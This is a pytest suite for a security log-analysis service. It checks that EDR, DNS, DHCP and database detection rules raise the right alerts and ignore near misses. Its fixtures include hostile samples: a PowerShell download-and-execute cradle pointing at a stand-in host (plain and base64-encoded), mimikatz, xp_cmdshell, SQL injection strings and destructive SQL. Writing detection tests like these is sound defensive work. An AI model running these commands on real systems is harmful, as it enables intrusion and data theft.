import base64
import csv
import json
from io import StringIO

import pytest

from database import store


TIMESTAMP = "2024-02-01T10:00:00Z"


def event(source_ip="192.0.2.201", **fields):
    return {
        "timestamp": TIMESTAMP, "source_ip": source_ip, "action": "event",
        "user": "analyst", "host": "endpoint-01", **fields,
    }


def submit(client, source, records):
    text = "\n".join(json.dumps(item) for item in records)
    return client.post("/api/analysis", params={"source": source}, json={"text": text}).json()


@pytest.mark.parametrize(("source", "fields", "alert_type"), [
    ("edr", {"process_name": "mimikatz.exe"}, "edr_suspicious_process"),
    ("edr", {"process_name": "powershell.exe", "command_line": "IEX (New-Object Net.WebClient).DownloadString('https://bad.test/a')"}, "edr_suspicious_command"),
    ("edr", {"process_name": "powershell.exe", "command_line": "powershell.exe -ExecutionPolicy Bypass -File review.ps1"}, "edr_powershell"),
    ("edr", {"process_name": "powershell.exe", "command_line": "powershell -EncodedCommand " + base64.b64encode(
        "IEX (New-Object Net.WebClient).DownloadString('https://bad.test/a')".encode("utf-16le")
    ).decode("ascii")}, "edr_powershell"),
    ("edr", {"operation": "token_elevation", "previous_integrity_level": "medium", "integrity_level": "high"}, "edr_privilege_escalation"),
    ("dns", {"action": "query", "query_type": "TXT", "query_name": "payload.malware.test"}, "dns_suspicious_domain"),
    ("dns", {"action": "query", "query_type": "TXT", "query_name": "a" * 40 + ".example.test"}, "dns_tunneling"),
    ("dhcp", {"operation": "offer", "server_id": "192.0.2.1", "authorized": False}, "dhcp_rogue_server"),
    ("dhcp", {"operation": "assign", "lease_seconds": 30}, "dhcp_suspicious_lease"),
    ("dhcp", {"operation": "assign", "lease_seconds": 2592001}, "dhcp_suspicious_lease"),
    ("sqlserver", {"sql": "ALTER SERVER ROLE sysadmin ADD MEMBER analyst"}, "database_privilege_change"),
    ("sqlserver", {"sql": "bcp dbo.records out records.dat -c"}, "database_bulk_export"),
    ("sqlserver", {"sql": "EXEC xp_cmdshell 'whoami'"}, "database_suspicious_query"),
    ("sqlserver", {"sql": "SELECT id FROM users WHERE name = 'x' OR '1'='1'"}, "database_sql_injection"),
    ("sqlserver", {"sql": "DELETE FROM dbo.users"}, "database_destructive_operation"),
    ("sqlserver", {"sql": "SELECT * FROM dbo.payments", "object": "dbo.payments", "sensitive": True, "access_denied": True}, "database_sensitive_access"),
    ("sqlserver", {"sql": "SELECT * FROM dbo.payments", "object": "dbo.payments", "sensitive": True, "status": "success", "authorized": False}, "database_sensitive_data_access"),
    ("sqlserver", {"sql": "SELECT * FROM dbo.events", "affected_rows": 10000}, "database_bulk_access"),
    ("postgresql", {"sql": "ALTER ROLE analyst WITH SUPERUSER"}, "database_privilege_change"),
    ("postgresql", {"sql": "COPY (SELECT * FROM public.records) TO '/tmp/records.csv'"}, "database_bulk_export"),
    ("postgresql", {"sql": "COPY (SELECT * FROM users) TO PROGRAM 'cat'"}, "database_suspicious_query"),
    ("postgresql", {"sql": "SELECT id FROM users WHERE name = 'x' OR '1'='1'"}, "database_sql_injection"),
    ("postgresql", {"sql": "TRUNCATE TABLE public.sessions"}, "database_destructive_operation"),
    ("postgresql", {"sql": "SELECT * FROM public.customer_secrets", "object": "public.customer_secrets", "sensitive": True, "access_denied": True}, "database_sensitive_access"),
    ("postgresql", {"sql": "SELECT * FROM public.customer_secrets", "object": "public.customer_secrets", "sensitive": True, "status": "success", "authorized": False}, "database_sensitive_data_access"),
    ("postgresql", {"sql": "SELECT * FROM public.audit_events", "affected_rows": 10000}, "database_bulk_access"),
])
def test_source_specific_rules_emit_explained_evidence_and_entities(client, source, fields, alert_type):
    record = event(**fields)
    batch = submit(client, source, [record])
    alert = next(item for item in batch["alerts"] if item["alert_type"] == alert_type)
    raw = json.dumps(record)
    assert alert["evidence"][0]["raw_log"] == raw
    assert alert["evidence"][0]["source_batch_id"] == batch["id"]
    assert alert["description"]
    assert alert["confidence"] in {"HIGH", "MEDIUM"}
    assert alert["remediation"]
    assert alert["incident_id"]
    assert alert["affected_ips"] == ["192.0.2.201"]
    assert alert["affected_users"] == ["analyst"]
    assert alert["affected_hosts"] == ["endpoint-01"]
    assert alert["mitre_id"] or alert["alert_type"] == "edr_isolation"


def test_dns_domain_is_persisted_as_an_affected_entity(client):
    batch = submit(client, "dns", [event(
        action="query", query_type="A", query_name="host.malware.test",
    )])
    alert = next(item for item in batch["alerts"] if item["alert_type"] == "dns_suspicious_domain")
    assert alert["affected_domains"] == ["host.malware.test"]
    assert store.get_alert(alert["id"])["affected_domains"] == alert["affected_domains"]
    assert "host.malware.test" in store.get_incident(alert["incident_id"])["entities"]["domains"]


@pytest.mark.parametrize(("source", "invalid_fields"), [
    ("edr", {"authorized": "false"}),
    ("dns", {"query_type": "NOT_A_TYPE"}),
    ("dhcp", {"mac": "not-a-mac"}),
    ("sqlserver", {"affected_rows": "many"}),
    ("postgresql", {"sql": 10}),
])
def test_source_schema_rejects_malformed_security_fields(client, source, invalid_fields):
    batch = submit(client, source, [event(**invalid_fields)])
    assert batch["ingested"] == 0
    assert len(batch["errors"]) == 1
    assert batch["alerts"] == []


@pytest.mark.parametrize("source", ["edr", "dns", "dhcp", "sqlserver", "postgresql"])
def test_high_severity_label_and_benign_fields_do_not_establish_a_finding(client, source):
    record = event(action="malware", severity="CRITICAL", classification="privilege_change")
    batch = submit(client, source, [record])
    assert batch["alerts"] == []
    assert batch["unmatched_events"][0]["raw_log"] == json.dumps(record)


@pytest.mark.parametrize(("source", "fields", "expected_type"), [
    ("edr", {"process_name": "mimikatz.exe"}, "edr_suspicious_process"),
    ("dns", {"action": "query", "query_type": "A", "query_name": "host.malware.test"}, "dns_suspicious_domain"),
    ("dhcp", {"operation": "offer", "authorized": False, "server_id": "192.0.2.9"}, "dhcp_rogue_server"),
    ("sqlserver", {"sql": "EXEC xp_cmdshell 'whoami'"}, "database_suspicious_query"),
    ("postgresql", {"sql": "ALTER ROLE analyst WITH SUPERUSER"}, "database_privilege_change"),
])
def test_each_source_new_finding_is_attributed_only_to_its_submitting_batch(client, source, fields, expected_type):
    first = submit(client, source, [event(action="normal")])
    second = submit(client, source, [event(**fields)])
    assert first["alerts"] == []
    alert = next(item for item in second["alerts"] if item["alert_type"] == expected_type)
    assert {item["source_batch_id"] for item in alert["evidence"]} == {second["id"]}


def test_dns_volume_counts_only_queries_and_txt_bursts_can_span_batches(client):
    first_queries = [
        event(source_ip="192.0.2.202", action="query", query_type="TXT", query_name=f"q{i}.example.test")
        for i in range(5)
    ]
    first = submit(client, "dns", first_queries)
    second_queries = [
        event(source_ip="192.0.2.202", action="query", query_type="TXT", query_name=f"q{i + 5}.example.test")
        for i in range(5)
    ]
    second = submit(client, "dns", second_queries)
    alerts = {item["alert_type"]: item for item in second["alerts"]}
    assert "dns_txt_query_burst" in alerts
    assert len(alerts["dns_txt_query_burst"]["evidence"]) == 10
    assert {item["source_batch_id"] for item in alerts["dns_txt_query_burst"]["evidence"]} == {
        first["id"], second["id"],
    }


def test_dns_response_only_records_do_not_raise_query_volume(client):
    records = [
        event(source_ip="192.0.2.203", action="response", query_type="A", query_name=f"q{i}.example.test")
        for i in range(30)
    ]
    assert submit(client, "dns", records)["alerts"] == []


def test_encoded_powershell_requires_decodable_script_execution_marker(client):
    batch = submit(client, "edr", [event(
        process_name="powershell.exe", command_line="powershell -EncodedCommand abc",
    )])
    assert batch["alerts"] == []


def test_authorized_sensitive_database_read_is_not_reported_as_unauthorized(client):
    batch = submit(client, "sqlserver", [event(
        sql="SELECT * FROM dbo.customer_secrets", object="dbo.customer_secrets",
        sensitive=True, status="success", authorized=True,
    )])
    assert batch["alerts"] == []


@pytest.mark.parametrize("source", ["sqlserver", "postgresql"])
@pytest.mark.parametrize("sql", [
    "SELECT id FROM users WHERE id = 42",
    "SELECT id FROM active_users UNION SELECT id FROM archived_users",
    "SELECT id FROM users WHERE name = 'x' OR '1'='2'",
    "SELECT 'OR 1=1' AS example",
    "SELECT id FROM users -- OR 1=1",
])
def test_benign_database_queries_do_not_trigger_sql_injection(client, source, sql):
    batch = submit(client, source, [event(sql=sql)])
    assert "database_sql_injection" not in {
        item["alert_type"] for item in batch["alerts"]
    }


@pytest.mark.parametrize("source", ["sqlserver", "postgresql"])
@pytest.mark.parametrize("sql", [
    "SELECT id FROM users WHERE id = 0 OR 1=1",
    "SELECT id FROM users WHERE name = 'x' OR '1'='1'",
])
def test_database_injection_patterns_are_evaluated_from_sql_text(client, source, sql):
    batch = submit(client, source, [event(sql=sql)])
    alert = next(
        item for item in batch["alerts"]
        if item["alert_type"] == "database_sql_injection"
    )
    assert sql in alert["evidence"][0]["raw_log"]
    assert alert["mitre_id"] == "T1190"


@pytest.mark.parametrize("source", ["sqlserver", "postgresql"])
@pytest.mark.parametrize("sql", [
    "DELETE FROM users WHERE id = 42",
    "UPDATE users SET enabled = 0 WHERE id = 42",
    "SELECT 'DROP TABLE users' AS example",
    "SELECT 1 /* DROP TABLE users */",
])
def test_filtered_changes_and_sql_literals_are_not_destructive(client, source, sql):
    batch = submit(client, source, [event(sql=sql)])
    assert "database_destructive_operation" not in {
        item["alert_type"] for item in batch["alerts"]
    }


def test_dhcp_label_without_assignment_fields_does_not_trigger(client):
    batch = submit(client, "dhcp", [event(
        action="rogue_server", severity="CRITICAL", classification="rogue_server",
    )])
    assert batch["alerts"] == []


@pytest.mark.parametrize("source", ["sqlserver", "postgresql"])
def test_failed_database_login_threshold_crosses_submissions(client, source):
    records = [
        event(source_ip="192.0.2.204", operation="login", action="login", status="failed",
              user="app_user", attempt=index)
        for index in range(2)
    ]
    first = submit(client, source, records)
    second = submit(client, source, [
        event(source_ip="192.0.2.204", operation="login", action="login", status="failed",
              user="app_user", attempt=index + 2)
        for index in range(3)
    ])
    alert = next(item for item in second["alerts"] if item["alert_type"] == "database_unusual_login")
    assert len(alert["evidence"]) == 5
    assert {item["source_batch_id"] for item in alert["evidence"]} == {first["id"], second["id"]}


def test_dhcp_conflicting_ip_assignment_crosses_submissions(client):
    first = submit(client, "dhcp", [event(
        source_ip="192.0.2.1", operation="assign", assigned_ip="192.0.2.50",
        mac="aa:bb:cc:dd:ee:01", host="workstation-a",
    )])
    second = submit(client, "dhcp", [event(
        source_ip="192.0.2.1", operation="assign", assigned_ip="192.0.2.50",
        mac="aa:bb:cc:dd:ee:02", host="workstation-b",
    )])
    alert = next(item for item in second["alerts"] if item["alert_type"] == "dhcp_ip_conflict")
    assert {item["source_batch_id"] for item in alert["evidence"]} == {first["id"], second["id"]}
    assert {"workstation-a", "workstation-b"} <= set(alert["affected_hosts"])
    assert store.get_alert(alert["id"])["affected_hosts"] == alert["affected_hosts"]


def test_dhcp_offers_do_not_establish_conflicting_assignments(client):
    records = [
        event(operation="offer", assigned_ip="192.0.2.50", mac=f"aa:bb:cc:dd:ee:0{index}")
        for index in (1, 2)
    ]
    batch = submit(client, "dhcp", records)
    assert "dhcp_ip_conflict" not in {alert["alert_type"] for alert in batch["alerts"]}


def test_database_cooldowns_do_not_suppress_other_engine(client):
    first = submit(client, "sqlserver", [event(sql="DROP TABLE dbo.users")])
    second = submit(client, "postgresql", [event(sql="DROP TABLE public.users")])
    first_alert = next(a for a in first["alerts"] if a["alert_type"] == "database_destructive_operation")
    second_alert = next(a for a in second["alerts"] if a["alert_type"] == "database_destructive_operation")
    assert first_alert["id"] != second_alert["id"]
    assert first_alert["incident_id"] == second_alert["incident_id"]
    assert second_alert["evidence"][0]["event_type"] == "postgresql_audit"


@pytest.mark.parametrize(("source", "fields", "alert_type"), [
    ("edr", {"process_name": "mimikatz.exe"}, "edr_suspicious_process"),
    ("dns", {"action": "query", "query_type": "A", "query_name": "host.malware.test"}, "dns_suspicious_domain"),
    ("dhcp", {"operation": "offer", "server_id": "192.0.2.9", "authorized": False}, "dhcp_rogue_server"),
    ("sqlserver", {"sql": "EXEC xp_cmdshell 'whoami'"}, "database_suspicious_query"),
    ("postgresql", {"sql": "ALTER ROLE analyst WITH SUPERUSER"}, "database_privilege_change"),
])
@pytest.mark.parametrize("record_format", ["csv", "syslog"])
def test_structured_formats_use_existing_rules_and_original_evidence(client, source, fields, alert_type, record_format):
    record = event(**fields)
    if record_format == "csv":
        stream = StringIO(newline="")
        writer = csv.DictWriter(stream, fieldnames=list(record), lineterminator="\n")
        writer.writeheader()
        writer.writerow(record)
        text = stream.getvalue().rstrip("\n")
        raw = text.splitlines()[1]
    else:
        raw = f"<14>2024-02-01T10:00:00Z host secvanta-{source}: {json.dumps(record)}"
        text = raw
    response = client.post("/api/analysis", params={"source": source}, json={"text": text})
    batch = response.json()
    alert = next(item for item in batch["alerts"] if item["alert_type"] == alert_type)
    assert alert["evidence"][0]["raw_log"] == raw
    assert alert["evidence"][0]["line_number"] == (2 if record_format == "csv" else 1)
    assert alert["severity"] and alert["confidence"] and alert["mitre_id"] and alert["remediation"]


def test_csv_events_participate_in_cross_batch_dns_threshold(client):
    header = "source,timestamp,source_ip,action,query_type,query_name"
    first = client.post("/api/analysis", params={"source": "mixed"}, json={"text": "\n".join(
        [header] + [f"dns,{TIMESTAMP},192.0.2.240,query,TXT,q{i}.example.test" for i in range(5)]
    )}).json()
    second = client.post("/api/analysis", params={"source": "mixed"}, json={"text": "\n".join(
        [header] + [f"dns,{TIMESTAMP},192.0.2.240,query,TXT,q{i}.example.test" for i in range(5, 10)]
    )}).json()
    alert = next(a for a in second["alerts"] if a["alert_type"] == "dns_txt_query_burst")
    assert len(alert["evidence"]) == 10
    assert {item["source_batch_id"] for item in alert["evidence"]} == {first["id"], second["id"]}


def test_identical_csv_rows_with_different_headers_are_not_duplicates(client):
    row = f"{TIMESTAMP},192.0.2.240,event,mimikatz.exe"
    first = client.post("/api/analysis", params={"source": "edr"}, json={
        "text": "timestamp,source_ip,action,process_name\n" + row,
    }).json()
    second = client.post("/api/analysis", params={"source": "edr"}, json={
        "text": "timestamp,source_ip,action,target_process\n" + row,
    }).json()
    assert first["ingested"] == second["ingested"] == 1
    assert second["duplicates"] == 0
    assert second["alerts"] == []


def test_incident_correlation_requires_shared_entities_and_event_time(client):
    first = submit(client, "edr", [event(
        source_ip="192.0.2.241", user="alice", host="host-a", process_name="mimikatz.exe",
    )])["alerts"][0]
    unrelated = submit(client, "edr", [event(
        source_ip="192.0.2.242", user="bob", host="host-b", process_name="mimikatz.exe",
    )])["alerts"][0]
    old = submit(client, "edr", [event(
        source_ip="192.0.2.241", user="alice", host="host-a", process_name="mimikatz.exe",
        timestamp="2023-02-01T10:00:00Z",
    )])["alerts"][0]
    assert len({first["incident_id"], unrelated["incident_id"], old["incident_id"]}) == 3


@pytest.mark.parametrize(("source", "fields", "excluded"), [
    ("edr", {"process_name": "notepad.exe"}, "edr_suspicious_process"),
    ("edr", {"sha256": "0" * 64}, "edr_malware"),
    ("edr", {"command_line": "vssadmin list shadows"}, "edr_ransomware"),
    ("edr", {"process_name": "powershell.exe", "command_line": "powershell -File approved.ps1"}, "edr_powershell"),
    ("edr", {"process_name": "anydesk.exe", "authorized": True}, "edr_remote_tool"),
    ("edr", {"operation": "WriteProcessMemory"}, "edr_process_injection"),
    ("edr", {"operation": "registry_set", "registry_key": r"HKCU\Software\Example"}, "edr_persistence"),
    ("edr", {"operation": "token_elevation", "previous_integrity_level": "high", "integrity_level": "high"}, "edr_privilege_escalation"),
    ("edr", {"operation": "isolate_endpoint", "status": "failed"}, "edr_isolation"),
    ("dns", {"action": "query", "query_type": "A", "query_name": "example.test"}, "dns_suspicious_domain"),
    ("dns", {"action": "query", "query_type": "TXT", "query_name": "short.example.test"}, "dns_tunneling"),
    ("dns", {"action": "query", "query_type": "A", "query_name": "documentation.example.test"}, "dns_dga"),
    ("dhcp", {"operation": "offer", "server_id": "192.0.2.9", "authorized": True}, "dhcp_rogue_server"),
    ("dhcp", {"operation": "assign", "lease_seconds": 3600}, "dhcp_suspicious_lease"),
    ("sqlserver", {"sql": "SELECT 'GRANT ALL ON secrets' AS example"}, "database_privilege_change"),
    ("postgresql", {"sql": "SELECT 'DROP TABLE users' AS example"}, "database_destructive_operation"),
    ("postgresql", {"sql": "SELECT * FROM public.events", "affected_rows": 99}, "database_bulk_access"),
])
def test_source_rule_near_misses_do_not_raise_findings(client, source, fields, excluded):
    batch = submit(client, source, [event(**fields)])
    assert excluded not in {alert["alert_type"] for alert in batch["alerts"]}
